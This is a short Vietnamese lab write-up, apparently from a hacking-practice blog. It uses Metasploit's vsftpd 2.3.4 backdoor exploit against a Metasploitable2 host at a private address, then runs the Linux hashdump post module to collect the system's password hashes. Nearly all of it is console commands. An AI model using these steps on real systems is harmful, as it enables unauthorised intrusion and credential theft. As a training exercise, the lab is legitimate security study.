---
title: "LAB C5 - Sức mạnh của Post Modules"
date: 2021-06-16
category: "LEGAL-HACKING"
excerpt: "Lấy mật khẩu băm của máy tính."
draft: false
---Lấy mật khẩu băm của máy tính.

Xem codes:

Filesytems /usr/share/metasploit-framework/modules/post/linux/gather/

msf6 > use exploit/unix/ftp/vsftpd\_234\_backdoor

show options

![](/images/lab-c5-suc-manh-cua-post-modules-image-53.png)

msf6 exploit(unix/ftp/vsftpd\_234\_backdoor) > set RHOST 10.0.2.5

RHOST => 10.0.2.5

msf6 exploit(unix/ftp/vsftpd\_234\_backdoor) > show options

![](/images/lab-c5-suc-manh-cua-post-modules-image-54.png)

msf6 exploit(unix/ftp/vsftpd\_234\_backdoor) > exploit -j

![](/images/lab-c5-suc-manh-cua-post-modules-image-55.png)

msf6 exploit(unix/ftp/vsftpd\_234\_backdoor) > use post/linux/gather/hashdump

msf6 post(linux/gather/hashdump) > set SESSION 1

SESSION => 1

msf6 post(linux/gather/hashdump) > exploit

![](/images/lab-c5-suc-manh-cua-post-modules-image-56.png)

Thu được mã pass băm metasploit2
